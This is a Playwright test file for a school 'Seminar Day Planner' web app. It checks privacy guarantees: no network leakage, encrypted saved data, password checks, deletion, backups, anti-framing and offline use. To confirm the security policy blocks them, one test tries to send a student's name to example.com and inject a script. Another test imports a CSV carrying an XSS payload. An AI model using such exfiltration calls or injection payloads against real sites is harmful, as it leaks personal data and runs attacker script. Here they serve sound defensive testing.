/** The promises on the privacy page. If one of these fails, the site must not be released. */

import { expect, test } from "@playwright/test";
import {
  createPlanner,
  generateSchedule,
  importDemoFiles,
  NOTHING_STORED,
  openPage,
  PASSWORD,
  readStorage,
  signIn,
  watchForOutsideRequests,
} from "./helpers";

test("a whole planning session sends nothing and leaves nothing behind", async ({
  page,
  context,
}) => {
  const outside = watchForOutsideRequests(context);
  const sent: string[] = [];
  context.on("request", (request) => {
    if (request.method() !== "GET" || new URL(request.url()).search) sent.push(request.url());
  });
  await createPlanner(page);
  await importDemoFiles(page);
  await generateSchedule(page);
  await Promise.all([
    page.waitForEvent("download"),
    page.getByRole("button", { name: "Export schedule ZIP" }).click(),
  ]);

  expect(outside).toEqual([]);
  expect(sent).toEqual([]);
  expect(await readStorage(page)).toEqual(NOTHING_STORED);
  const savedFiles = await page.evaluate(async () => {
    const caches = await Promise.all(
      (await window.caches.keys()).map(async (name) => (await window.caches.open(name)).keys()),
    );
    return caches.flat().map((request) => new URL(request.url).pathname);
  });
  for (const file of savedFiles) {
    expect(file).toMatch(/^\/Seminar_Day_Planner\/(assets\/[\w.-]+|index\.html|icon\.svg)$/);
  }

  // Reloading warns first, and then everything is gone.
  const warnings: string[] = [];
  page.on("dialog", (dialog) => {
    warnings.push(dialog.type());
    void dialog.accept();
  });
  await page.reload();
  expect(warnings).toEqual(["beforeunload"]);
  await expect(page.getByRole("button", { name: "Create planner" })).toBeVisible();
});

test("the browser blocks the page from contacting any other site", async ({ page }) => {
  await page.goto("./");
  const blocked = await page.evaluate(async () => {
    const violations: string[] = [];
    document.addEventListener("securitypolicyviolation", (event) =>
      violations.push(event.effectiveDirective),
    );
    await fetch("https://example.com/?student=Maya").catch(() => undefined);
    navigator.sendBeacon("https://example.com/", "Maya");
    new Image().src = "https://example.com/?student=Maya";
    const script = document.createElement("script");
    script.textContent = "window.injected = true";
    document.head.append(script);
    await new Promise((resolve) => setTimeout(resolve, 200));
    return { violations, injected: "injected" in window };
  });
  expect(blocked.violations).toEqual(
    expect.arrayContaining(["connect-src", "img-src", "script-src-elem"]),
  );
  expect(blocked.injected).toBe(false);
});

test("a saved planner is encrypted and needs its password", async ({ page }) => {
  await createPlanner(page, { save: true });
  await importDemoFiles(page);
  await expect(page.getByText("Saved on this computer")).toBeVisible();

  const stored = await page.evaluate(async () => {
    const db = await new Promise<IDBDatabase>((resolve) => {
      const opening = indexedDB.open("seminar-day-planner");
      opening.onsuccess = () => resolve(opening.result);
    });
    const names = [...db.objectStoreNames];
    const bytes = await new Promise<Uint8Array>((resolve) => {
      const reading = db.transaction("saved-planner").objectStore("saved-planner").getAll();
      reading.onsuccess = () => resolve(reading.result[0]);
    });
    db.close();
    return { names, size: bytes.length, text: new TextDecoder("latin1").decode(bytes) };
  });
  expect(stored.names).toEqual(["saved-planner"]);
  expect(stored.size).toBeGreaterThan(50_000);
  for (const secret of ["Example High", "example.test", "Robotics", "SQLite format"]) {
    expect(stored.text).not.toContain(secret);
  }

  await page.reload();
  await expect(page.getByRole("heading", { level: 1 })).toHaveText("Staff sign in");
  await signIn(page, "not the password");
  await expect(page.getByText("That password did not match.")).toBeVisible();
  await signIn(page);
  await expect(page.getByText("248 students").first()).toBeVisible();
});

test("only one tab can open a saved planner", async ({ page, context }) => {
  await createPlanner(page, { save: true });
  const second = await context.newPage();
  await second.goto("./");
  await signIn(second);
  await expect(second.getByText("This planner is open in another tab.")).toBeVisible();
  await page.close();
  await signIn(second);
  await expect(second.getByRole("heading", { level: 1 })).toHaveText("Seminar Day at a glance");
});

test("saving can be turned off, and everything can be deleted", async ({ page }) => {
  await createPlanner(page, { save: true });
  await openPage(page, "Settings");
  await page.getByLabel("Save on this computer").click();
  await expect(page.getByText("The copy on this computer was erased.")).toBeVisible();
  expect(await readStorage(page)).toEqual(NOTHING_STORED);
  await page.getByLabel("Save on this computer").click();
  await expect(page.getByText("Every change is saved in this browser")).toBeVisible();

  await page.getByRole("button", { name: "Delete everything" }).click();
  const dialog = page.getByRole("dialog");
  await expect(dialog.getByRole("button", { name: "Delete everything" })).toBeDisabled();
  await dialog.getByLabel('Type "delete" to confirm').fill("delete");
  await dialog.getByRole("button", { name: "Delete everything" }).click();
  await expect(page.getByRole("button", { name: "Create planner" })).toBeVisible();
  expect(await readStorage(page)).toEqual(NOTHING_STORED);
});

test("a backup moves a planner to another computer", async ({ page, browser }) => {
  await createPlanner(page);
  await importDemoFiles(page);
  await openPage(page, "Settings");
  await expect(page.getByText("Some changes are only in this tab.")).toBeVisible();
  const downloading = page.waitForEvent("download");
  await page.getByRole("button", { name: "Download encrypted backup" }).click();
  const path = await (await downloading).path();
  await expect(page.getByText("Some changes are only in this tab.")).toBeHidden();

  const elsewhere = await (await browser.newContext()).newPage();
  await elsewhere.goto(page.url().split("#")[0] ?? "");
  await elsewhere.getByRole("button", { name: "Open a backup" }).click();
  await elsewhere.getByLabel("Backup file").setInputFiles(path);
  await elsewhere.getByLabel("Password it was saved with").fill("not the password");
  await elsewhere.getByRole("button", { name: "Open backup" }).click();
  await expect(elsewhere.getByText("That password did not match.")).toBeVisible();
  await elsewhere.getByLabel("Password it was saved with").fill(PASSWORD);
  await elsewhere.getByRole("button", { name: "Open backup" }).click();
  await expect(elsewhere.getByText("248 student records are ready.")).toBeVisible();
});

test("text from a file is never run as code", async ({ page }) => {
  await createPlanner(page);
  await openPage(page, "Data imports");
  const title = "<img src=x onerror=alert(1)><b>Robotics</b>";
  await page.locator("input[type=file]").setInputFiles({
    name: "seminars.csv",
    mimeType: "text/csv",
    buffer: Buffer.from(
      `title,presenter,room,capacity,periods\n${title},Mr. Harris,201,18,"1,2,3"\n`,
    ),
  });
  await expect(page.getByRole("cell", { name: title, exact: true })).toBeVisible();
  await page.getByRole("button", { name: "Confirm 1 row" }).click();
  await openPage(page, "Seminars");
  await expect(page.getByRole("cell", { name: title, exact: true })).toBeVisible();
  await expect(page.locator("main img, main b")).toHaveCount(0);
});

test("the page refuses to run inside another site", async ({ page, baseURL }) => {
  await page.route("**/frame.html", (route) =>
    route.fulfill({ contentType: "text/html", body: `<iframe src="${baseURL}"></iframe>` }),
  );
  await page.goto("./frame.html");
  const frame = page.frameLocator("iframe");
  await expect(frame.getByText("Open the Seminar Day Planner in its own tab.")).toBeVisible();
  await expect(frame.getByRole("button")).toHaveCount(0);
});

test("the planner works without a connection after the first visit", async ({
  page,
  context,
  browserName,
}) => {
  test.skip(browserName !== "chromium", "Only Chromium can go offline with a service worker.");
  await page.goto("./");
  await page.evaluate(() => navigator.serviceWorker.ready);
  await context.setOffline(true);
  await page.reload();
  await createPlanner(page);
  await importDemoFiles(page);
  await generateSchedule(page);
  await expect(page.getByText("Validated")).toBeVisible();
});
